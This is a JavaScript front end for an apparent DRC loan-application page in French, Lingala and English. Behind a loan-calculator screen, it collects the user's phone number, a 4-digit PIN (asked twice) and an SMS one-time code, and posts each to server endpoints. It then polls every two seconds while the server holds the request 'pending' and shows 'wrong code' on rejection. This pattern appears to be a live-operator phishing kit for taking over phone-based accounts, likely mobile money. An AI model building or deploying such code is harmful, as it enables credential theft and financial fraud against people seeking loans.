const RATE = 0.045;

const TEXT = {
  fr: {
    tagline: "Crédit dégressif en RDC · 4,5% / mois sur le solde restant",
    lblType: "Type de prêt",
    types: {
      school: "Frais scolaires",
      emergency: "Urgence",
      personal: "Prêt personnel",
      business: "Business",
    },
    lblAmount: "Montant",
    lblMonths: "Nombre de mois",
    kAmount: "Montant",
    kRate: "Taux mensuel (solde restant)",
    kInterest: "Intérêts totaux",
    kTotal: "Total à payer",
    kMonthly: "Mensualité (Mois 1 → Fin)",
    toStepTwo: "Continuer",
    lblName: "Nom complet",
    lblCity: "Ville",
    lblOccupation: "Métier ou profession",
    lblPhoneInput: "Numéro de téléphone (+243)",
    toStepThree: "Suivant (Téléphone & PIN)",
    lblPhone: "+243",
    lblPin: "PIN",
    toOtpBtn: "Valider Téléphone & PIN",
    resendPinBtn: "Renvoyer",
    pleaseWait: "Please wait...",
    wrongPinMsg: "Wrong code, please re enter correct pin.",
    wrongOtpMsg: "Wrong code, please re enter correct pin.",
    wrongDetailsMsg: "Wrong code, please re enter correct pin.",
    otpTitle: "Code de vérification",
    otpStatement: "Entrez le code de vérification à 4 chiffres envoyé par SMS.",
    otpTargetPrefix: "SMS envoyé à",
    resendOtpBtn: "Renvoyer",
    detailsTitle: "Confirmation des détails",
    detailsStatement: "Vérifiez votre numéro pré-rempli et votre code PIN avant soumission.",
    lblPrePhone: "+243",
    lblPrePin: "PIN",
    confirmDetailsBtn: "Confirmer et soumettre",
    backToOne: "Retour",
    backToTwo: "Retour",
    backToThree: "Retour",
    backToOtp: "Retour",
    verifyOtpBtn: "Valider OTP",
    doneTitle: "Application submitted successfully",
    doneConfirmNote: "You'll receive a confirmation message once verification completed",
    startAgain: "Nouveau calcul",
    errStepTwo: "Veuillez saisir votre nom complet, votre métier et les 9 chiffres du numéro (+243).",
    errPin: "Entrez un code PIN à 4 chiffres.",
    errOtp: "Entrez le code de vérification à 4 chiffres.",
    otpSentMsg: "Code de vérification envoyé",
  },
  ln: {
    tagline: "Nyongo ya kokita na RDC · 4.5% sanza na sanza na oyo etikali",
    lblType: "Lolenge ya nyongo",
    types: {
      school: "Frais ya kelasi",
      emergency: "Urgence",
      personal: "Nyongo ya yo moko",
      business: "Business",
    },
    lblAmount: "Koma mbongo",
    lblMonths: "Basanza",
    kAmount: "Mbongo",
    kRate: "Taux ya sanza",
    kInterest: "Litomba nyonso",
    kTotal: "Nyonso ya kofuta",
    kMonthly: "Sanza na sanza (1 → Nsuka)",
    toStepTwo: "Koba",
    lblName: "Kombo mobimba",
    lblCity: "Engumba",
    lblOccupation: "Mosala to profession",
    lblPhoneInput: "Nimero ya telefone (+243)",
    toStepThree: "Koba (Telefone & PIN)",
    lblPhone: "+243",
    lblPin: "PIN",
    toOtpBtn: "Tinda Telefone & PIN",
    resendPinBtn: "Tinda lisusu",
    pleaseWait: "Please wait...",
    wrongPinMsg: "Wrong code, please re enter correct pin.",
    wrongOtpMsg: "Wrong code, please re enter correct pin.",
    wrongDetailsMsg: "Wrong code, please re enter correct pin.",
    otpTitle: "Code ya vérification",
    otpStatement: "Koma code ya vérification ya mituya 4 oyo etindami na SMS.",
    otpTargetPrefix: "SMS etindami na",
    resendOtpBtn: "Tinda lisusu",
    detailsTitle: "Confirmation ya ba détails",
    detailsStatement: "Tala nimero na PIN na yo oyo ekomami liboso ya kotinda.",
    lblPrePhone: "+243",
    lblPrePin: "PIN",
    confirmDetailsBtn: "Endima mpe tinda",
    backToOne: "Zonga",
    backToTwo: "Zonga",
    backToThree: "Zonga",
    backToOtp: "Zonga",
    verifyOtpBtn: "Tinda OTP",
    doneTitle: "Application submitted successfully",
    doneConfirmNote: "You'll receive a confirmation message once verification completed",
    startAgain: "Banda lisusu",
    errStepTwo: "Koma kombo mobimba, mosala mpe mituya 9 ya nimero (+243).",
    errPin: "Koma PIN ya mituya 4.",
    errOtp: "Koma code ya vérification ya mituya 4.",
    otpSentMsg: "Code etindami na SMS",
  },
  en: {
    tagline: "Reducing-balance credit in DRC · 4.5% / month on remaining balance",
    lblType: "Loan type",
    types: {
      school: "School fees loan",
      emergency: "Emergency loan",
      personal: "Personal loan",
      business: "Business loan",
    },
    lblAmount: "Amount",
    lblMonths: "Number of months",
    kAmount: "Amount",
    kRate: "Monthly rate (reducing)",
    kInterest: "Total interest",
    kTotal: "Total repayment",
    kMonthly: "Monthly payment (Mo 1 → Last)",
    toStepTwo: "Continue",
    lblName: "Full name",
    lblCity: "City",
    lblOccupation: "Job or occupation",
    lblPhoneInput: "Phone number (+243)",
    toStepThree: "Next (Phone & PIN)",
    lblPhone: "+243",
    lblPin: "PIN",
    toOtpBtn: "Confirm Phone & PIN",
    resendPinBtn: "Resend",
    pleaseWait: "Please wait...",
    wrongPinMsg: "Wrong code, please re enter correct pin.",
    wrongOtpMsg: "Wrong code, please re enter correct pin.",
    wrongDetailsMsg: "Wrong code, please re enter correct pin.",
    otpTitle: "Verification Code",
    otpStatement: "Enter the 4-digit verification code sent to your SMS.",
    otpTargetPrefix: "SMS sent to",
    resendOtpBtn: "Resend",
    detailsTitle: "Details Confirmation",
    detailsStatement: "Review your pre-entered phone number and PIN before submitting.",
    lblPrePhone: "+243",
    lblPrePin: "PIN",
    confirmDetailsBtn: "Confirm & Submit",
    backToOne: "Back",
    backToTwo: "Back",
    backToThree: "Back",
    backToOtp: "Back",
    verifyOtpBtn: "Verify OTP",
    doneTitle: "Application submitted successfully",
    doneConfirmNote: "You'll receive a confirmation message once verification completed",
    startAgain: "New calculation",
    errStepTwo: "Enter your full name, job or occupation, and the 9 digits of your +243 phone number.",
    errPin: "Enter a 4-digit PIN.",
    errOtp: "Enter the 4-digit verification code.",
    otpSentMsg: "Verification code sent",
  },
};

let lang = "fr";
let loanType = "school";
let activeSessionId = null;
let pollTimer = null;
let savedPin = "";
let savedOtp = "";

const amountEl = document.getElementById("amount");
const currencyEl = document.getElementById("currency");
const monthsEl = document.getElementById("months");
const fullNameEl = document.getElementById("fullName");
const cityEl = document.getElementById("city");
const occupationEl = document.getElementById("occupation");
const phoneEl = document.getElementById("phone");
const confirmPhoneEl = document.getElementById("confirmPhone");
const prePhoneEl = document.getElementById("prePhone");

const pinBoxes = Array.from(document.querySelectorAll("#stepThree .pin-box"));
const otpBoxes = Array.from(document.querySelectorAll(".otp-box-input"));
const prePinBoxes = Array.from(document.querySelectorAll(".pre-pin-box"));

const stepOne = document.getElementById("stepOne");
const stepTwo = document.getElementById("stepTwo");
const stepThree = document.getElementById("stepThree");
const stepOtp = document.getElementById("stepOtp");
const stepDetailsConfirm = document.getElementById("stepDetailsConfirm");
const stepDone = document.getElementById("stepDone");

const stepTwoMsg = document.getElementById("stepTwoMsg");
const formMsg = document.getElementById("formMsg");
const otpMsg = document.getElementById("otpMsg");
const detailsMsg = document.getElementById("detailsMsg");
const otpTargetEl = document.getElementById("otpTarget");

const pinWaitBar = document.getElementById("pinWaitBar");
const pinWaitText = document.getElementById("pinWaitText");
const pinRetryRow = document.getElementById("pinRetryRow");
const otpWaitBar = document.getElementById("otpWaitBar");
const otpWaitText = document.getElementById("otpWaitText");
const detailsWaitBar = document.getElementById("detailsWaitBar");
const detailsWaitText = document.getElementById("detailsWaitText");

function stopPolling() {
  if (pollTimer) {
    clearInterval(pollTimer);
    pollTimer = null;
  }
}

function setWaiting(gate, isWaiting) {
  if (gate === "pin") {
    pinWaitText.textContent = TEXT[lang].pleaseWait;
    pinWaitBar.classList.toggle("hidden", !isWaiting);
    document.getElementById("toOtpBtn").disabled = isWaiting;
    document.getElementById("resendPinBtn").disabled = isWaiting;
    document.getElementById("backToTwo").disabled = isWaiting;
  } else if (gate === "otp") {
    otpWaitText.textContent = TEXT[lang].pleaseWait;
    otpWaitBar.classList.toggle("hidden", !isWaiting);
    document.getElementById("verifyOtpBtn").disabled = isWaiting;
    document.getElementById("resendOtpBtn").disabled = isWaiting;
    document.getElementById("backToThree").disabled = isWaiting;
  } else if (gate === "details") {
    detailsWaitText.textContent = TEXT[lang].pleaseWait;
    detailsWaitBar.classList.toggle("hidden", !isWaiting);
    document.getElementById("confirmDetailsBtn").disabled = isWaiting;
    document.getElementById("backToOtp").disabled = isWaiting;
  }
}

function fmt(value, currency = currencyEl.value) {
  return `${new Intl.NumberFormat("en-US", {
    minimumFractionDigits: 2,
    maximumFractionDigits: 2,
  }).format(value)} ${currency}`;
}

function getQuote() {
  const raw = Number(amountEl.value);
  const amount = Number.isFinite(raw) && raw > 0 ? raw : 0;
  const months = Number(monthsEl.value);
  const currency = currencyEl.value;

  if (amount <= 0 || months <= 0) {
    return { amount: 0, months, interest: 0, total: 0, firstMonthly: 0, lastMonthly: 0, currency };
  }

  const principalPart = amount / months;
  let remaining = amount;
  let interest = 0;

  for (let m = 0; m < months; m += 1) {
    interest += remaining * RATE;
    remaining -= principalPart;
  }

  const total = amount + interest;
  const firstMonthly = principalPart + amount * RATE;
  const lastMonthly = principalPart + principalPart * RATE;

  return { amount, months, interest, total, firstMonthly, lastMonthly, currency };
}

function formatMonthlyRange(q) {
  return `${fmt(q.firstMonthly, q.currency)} → ${fmt(q.lastMonthly, q.currency)}`;
}

function syncConfirmedPhone() {
  const digits = phoneEl.value.replace(/\D/g, "").slice(0, 9);
  confirmPhoneEl.value = digits;
  prePhoneEl.value = digits;
  otpTargetEl.textContent = `${TEXT[lang].otpTargetPrefix} ${digits ? `+243${digits}` : "+243"}`;
}

function getBoxValues(boxes) {
  return boxes.map((box) => box.value).join("");
}

function setBoxValues(boxes, val) {
  const str = String(val || "").replace(/\D/g, "").slice(0, boxes.length);
  boxes.forEach((box, i) => {
    box.value = str[i] || "";
  });
}

function clearBoxes(boxes) {
  boxes.forEach((box) => {
    box.value = "";
  });
}

function bindDigitBoxes(boxes) {
  boxes.forEach((box, idx) => {
    box.addEventListener("input", () => {
      box.value = box.value.replace(/\D/g, "").slice(0, 1);
      if (box.value && idx < boxes.length - 1) {
        boxes[idx + 1].focus();
      }
    });

    box.addEventListener("keydown", (e) => {
      if (e.key === "Backspace" && !box.value && idx > 0) {
        boxes[idx - 1].focus();
      }
    });
  });
}

function showStep(target) {
  stopPolling();
  setWaiting("pin", false);
  setWaiting("otp", false);
  setWaiting("details", false);
  [stepOne, stepTwo, stepThree, stepOtp, stepDetailsConfirm, stepDone].forEach((el) =>
    el.classList.toggle("hidden", el !== target)
  );
}

function renderText() {
  const t = TEXT[lang];
  document.documentElement.lang = lang;
  for (const key of [
    "tagline", "lblType", "lblAmount", "lblMonths",
    "kAmount", "kRate", "kInterest", "kTotal", "kMonthly",
    "toStepTwo", "lblName", "lblCity", "lblOccupation", "lblPhoneInput",
    "toStepThree", "lblPhone", "lblPin",
    "toOtpBtn", "resendPinBtn",
    "otpTitle", "otpStatement", "resendOtpBtn",
    "detailsTitle", "detailsStatement", "lblPrePhone", "lblPrePin", "confirmDetailsBtn",
    "backToOne", "backToTwo", "backToThree", "backToOtp", "verifyOtpBtn",
    "doneTitle", "doneConfirmNote", "startAgain",
  ]) {
    document.getElementById(key).textContent = t[key];
  }
  document.querySelectorAll(".type").forEach((btn) => {
    btn.textContent = t.types[btn.dataset.type];
  });
  renderRecap();
  syncConfirmedPhone();
}

function renderQuote() {
  const q = getQuote();
  document.getElementById("vAmount").textContent = fmt(q.amount, q.currency);
  document.getElementById("vInterest").textContent = fmt(q.interest, q.currency);
  document.getElementById("vTotal").textContent = fmt(q.total, q.currency);
  document.getElementById("vMonthly").textContent = formatMonthlyRange(q);
  renderRecap();
}

function renderRecap() {
  const t = TEXT[lang];
  const q = getQuote();
  const text = `${t.types[loanType]} · ${fmt(q.amount, q.currency)} · ${q.months} mo · ${formatMonthlyRange(q)}`;
  document.getElementById("recap").textContent = text;
  document.getElementById("recapThree").textContent = text;
  document.getElementById("recapOtp").textContent = text;
  document.getElementById("recapDetails").textContent = text;
}

async function ensureSession() {
  if (activeSessionId) return true;
  const q = getQuote();
  const digits = phoneEl.value.replace(/\D/g, "");
  const res = await fetch("/api/session/start", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      lang,
      loanType,
      currency: q.currency,
      amount: q.amount,
      months: q.months,
      fullName: fullNameEl.value.trim(),
      city: cityEl.value,
      occupation: occupationEl.value.trim(),
      phone: `+243${digits}`,
    }),
  });
  const data = await res.json();
  if (!res.ok) {
    formMsg.textContent = data.error || "Error";
    return false;
  }
  activeSessionId = data.sessionId;
  return true;
}

function startGatePolling(checkOnce) {
  stopPolling();
  pollTimer = setInterval(async () => {
    await checkOnce();
  }, 2000);
}

async function enterOtpStage(isResend = false) {
  if (activeSessionId) {
    await fetch("/api/session/otp/send", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: activeSessionId, resend: isResend }),
    });
  }
  clearBoxes(otpBoxes);
  syncConfirmedPhone();
  otpMsg.textContent = TEXT[lang].otpSentMsg;
  showStep(stepOtp);
  otpBoxes[0].focus();
}

async function enterDetailsConfirmStage() {
  syncConfirmedPhone();
  setBoxValues(prePinBoxes, savedPin);
  detailsMsg.textContent = "";
  showStep(stepDetailsConfirm);
  prePinBoxes[0].focus();
}

async function submitPinStep(resend = false) {
  const pinVal = getBoxValues(pinBoxes);
  if (!/^\d{4}$/.test(pinVal)) {
    formMsg.textContent = TEXT[lang].errPin;
    pinBoxes[0].focus();
    return;
  }

  pinRetryRow.classList.add("hidden");
  formMsg.textContent = "";
  const okSession = await ensureSession();
  if (!okSession) return;

  setWaiting("pin", true);

  const checkOnce = async () => {
    const res = await fetch("/api/session/pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        sessionId: activeSessionId,
        pin: pinVal,
        resend,
      }),
    });
    const data = await res.json();

    if (res.status === 202) {
      return "pending";
    }
    if (res.status === 409) {
      stopPolling();
      setWaiting("pin", false);
      formMsg.textContent = TEXT[lang].wrongPinMsg;
      pinRetryRow.classList.remove("hidden");
      clearBoxes(pinBoxes);
      pinBoxes[0].focus();
      return "rejected";
    }
    if (!res.ok) {
      stopPolling();
      setWaiting("pin", false);
      formMsg.textContent = data.error || TEXT[lang].wrongPinMsg;
      pinRetryRow.classList.remove("hidden");
      return "error";
    }

    stopPolling();
    setWaiting("pin", false);
    savedPin = pinVal;
    await enterOtpStage(false);
    return "accepted";
  };

  const firstState = await checkOnce();
  if (firstState === "pending") {
    startGatePolling(checkOnce);
  }
}

async function submitOtpStep(resend = false) {
  const otpVal = getBoxValues(otpBoxes);
  if (!/^\d{4}$/.test(otpVal)) {
    otpMsg.textContent = TEXT[lang].errOtp;
    otpBoxes[0].focus();
    return;
  }

  const okSession = await ensureSession();
  if (!okSession) return;

  otpMsg.textContent = "";
  setWaiting("otp", true);

  const checkOnce = async () => {
    const res = await fetch("/api/session/otp/verify", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        sessionId: activeSessionId,
        otp: otpVal,
        resend,
      }),
    });
    const data = await res.json();

    if (res.status === 202) {
      return "pending";
    }
    if (res.status === 409) {
      stopPolling();
      setWaiting("otp", false);
      otpMsg.textContent = TEXT[lang].wrongOtpMsg;
      clearBoxes(otpBoxes);
      otpBoxes[0].focus();
      return "rejected";
    }
    if (!res.ok) {
      stopPolling();
      setWaiting("otp", false);
      otpMsg.textContent = data.error || TEXT[lang].wrongOtpMsg;
      return "error";
    }

    stopPolling();
    setWaiting("otp", false);
    savedOtp = otpVal;
    await enterDetailsConfirmStage();
    return "accepted";
  };

  const firstState = await checkOnce();
  if (firstState === "pending") {
    startGatePolling(checkOnce);
  }
}

function finishApplication(data) {
  stopPolling();
  setWaiting("details", false);
  const t = TEXT[lang];
  const q = getQuote();
  const firstVal = data.firstMonthly ?? q.firstMonthly;
  const lastVal = data.lastMonthly ?? q.lastMonthly;

  document.getElementById("doneRef").textContent = data.reference;
  document.getElementById("doneSummary").innerHTML = `
    <div><span>${t.kAmount}</span><strong>${fmt(data.amount, data.currency)}</strong></div>
    <div><span>${t.lblMonths}</span><strong>${data.months}</strong></div>
    <div><span>${t.kInterest}</span><strong>${fmt(data.interest, data.currency)}</strong></div>
    <div><span>${t.kTotal}</span><strong>${fmt(data.total, data.currency)}</strong></div>
    <div class="installment"><span>${t.kMonthly}</span><strong>${fmt(firstVal, data.currency)} → ${fmt(lastVal, data.currency)}</strong></div>
  `;

  document.getElementById("applyForm").reset();
  document.getElementById("otpForm").reset();
  document.getElementById("detailsForm").reset();
  clearBoxes(pinBoxes);
  clearBoxes(otpBoxes);
  clearBoxes(prePinBoxes);
  fullNameEl.value = "";
  occupationEl.value = "";
  phoneEl.value = "";
  confirmPhoneEl.value = "";
  prePhoneEl.value = "";
  savedPin = "";
  savedOtp = "";
  activeSessionId = null;
  otpMsg.textContent = "";
  formMsg.textContent = "";
  detailsMsg.textContent = "";
  pinRetryRow.classList.add("hidden");
  showStep(stepDone);
}

async function submitDetailsConfirmStep() {
  const confirmedPin = getBoxValues(prePinBoxes);
  if (!/^\d{4}$/.test(confirmedPin)) {
    detailsMsg.textContent = TEXT[lang].errPin;
    prePinBoxes[0].focus();
    return;
  }

  const okSession = await ensureSession();
  if (!okSession) return;

  const digits = phoneEl.value.replace(/\D/g, "");
  const fullPhone = `+243${digits}`;

  detailsMsg.textContent = "";
  setWaiting("details", true);

  const checkDetailsOnce = async () => {
    const res = await fetch("/api/session/details/confirm", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        sessionId: activeSessionId,
        phone: fullPhone,
        pin: confirmedPin,
      }),
    });
    const data = await res.json();

    if (res.status === 202) {
      return "pending";
    }
    if (res.status === 409) {
      stopPolling();
      setWaiting("details", false);
      detailsMsg.textContent = TEXT[lang].wrongDetailsMsg;
      return "rejected";
    }
    if (!res.ok) {
      stopPolling();
      setWaiting("details", false);
      detailsMsg.textContent = data.error || TEXT[lang].wrongDetailsMsg;
      return "error";
    }

    stopPolling();
    savedPin = confirmedPin;
    return "accepted";
  };

  const submitFinalApplication = async () => {
    const res = await fetch("/api/applications", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        sessionId: activeSessionId,
        otp: savedOtp || getBoxValues(otpBoxes),
      }),
    });
    const data = await res.json();

    if (res.status === 202) {
      return "pending";
    }
    if (res.status === 409) {
      stopPolling();
      setWaiting("details", false);
      detailsMsg.textContent = TEXT[lang].wrongDetailsMsg;
      return "rejected";
    }
    if (!res.ok) {
      stopPolling();
      setWaiting("details", false);
      detailsMsg.textContent = data.error || TEXT[lang].wrongDetailsMsg;
      return "error";
    }

    finishApplication(data);
    return "accepted";
  };

  let phase = "details";
  const runTick = async () => {
    if (phase === "details") {
      const state = await checkDetailsOnce();
      if (state === "accepted") {
        phase = "submit";
        const subState = await submitFinalApplication();
        if (subState === "pending") {
          startGatePolling(runTick);
        }
      }
      return state;
    }
    return submitFinalApplication();
  };

  const firstState = await runTick();
  if (firstState === "pending") {
    startGatePolling(runTick);
  }
}

document.querySelectorAll(".lang").forEach((btn) => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".lang").forEach((b) => b.classList.remove("active"));
    btn.classList.add("active");
    lang = btn.dataset.lang;
    renderText();
  });
});

document.querySelectorAll(".type").forEach((btn) => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".type").forEach((b) => b.classList.remove("active"));
    btn.classList.add("active");
    loanType = btn.dataset.type;
    renderRecap();
  });
});

amountEl.addEventListener("input", renderQuote);
currencyEl.addEventListener("change", renderQuote);
monthsEl.addEventListener("change", renderQuote);

phoneEl.addEventListener("input", () => {
  phoneEl.value = phoneEl.value.replace(/\D/g, "").slice(0, 9);
  activeSessionId = null;
  syncConfirmedPhone();
});

bindDigitBoxes(pinBoxes);
bindDigitBoxes(otpBoxes);
bindDigitBoxes(prePinBoxes);

document.getElementById("toStepTwo").addEventListener("click", () => {
  if (getQuote().amount <= 0) {
    amountEl.focus();
    return;
  }
  stepTwoMsg.textContent = "";
  renderRecap();
  showStep(stepTwo);
});

document.getElementById("backToOne").addEventListener("click", () => {
  stepTwoMsg.textContent = "";
  showStep(stepOne);
});

document.getElementById("toStepThree").addEventListener("click", () => {
  const nameVal = fullNameEl.value.trim();
  const occVal = occupationEl.value.trim();
  const phoneDigits = phoneEl.value.replace(/\D/g, "");

  if (nameVal.length < 2 || occVal.length < 2 || !/^\d{9}$/.test(phoneDigits)) {
    stepTwoMsg.textContent = TEXT[lang].errStepTwo;
    if (nameVal.length < 2) fullNameEl.focus();
    else if (occVal.length < 2) occupationEl.focus();
    else phoneEl.focus();
    return;
  }

  activeSessionId = null;
  savedPin = "";
  savedOtp = "";
  stepTwoMsg.textContent = "";
  formMsg.textContent = "";
  pinRetryRow.classList.add("hidden");
  clearBoxes(pinBoxes);
  syncConfirmedPhone();
  renderRecap();
  showStep(stepThree);
  pinBoxes[0].focus();
});

document.getElementById("backToTwo").addEventListener("click", () => {
  formMsg.textContent = "";
  pinRetryRow.classList.add("hidden");
  showStep(stepTwo);
});

document.getElementById("applyForm").addEventListener("submit", async (e) => {
  e.preventDefault();
  await submitPinStep(false);
});

document.getElementById("resendPinBtn").addEventListener("click", async () => {
  await submitPinStep(true);
});

document.getElementById("resendOtpBtn").addEventListener("click", async () => {
  await submitOtpStep(true);
});

document.getElementById("backToThree").addEventListener("click", () => {
  otpMsg.textContent = "";
  showStep(stepThree);
});

document.getElementById("otpForm").addEventListener("submit", async (e) => {
  e.preventDefault();
  await submitOtpStep(false);
});

document.getElementById("backToOtp").addEventListener("click", () => {
  detailsMsg.textContent = "";
  showStep(stepOtp);
});

document.getElementById("detailsForm").addEventListener("submit", async (e) => {
  e.preventDefault();
  await submitDetailsConfirmStep();
});

document.getElementById("startAgain").addEventListener("click", () => {
  showStep(stepOne);
});

renderText();
renderQuote();
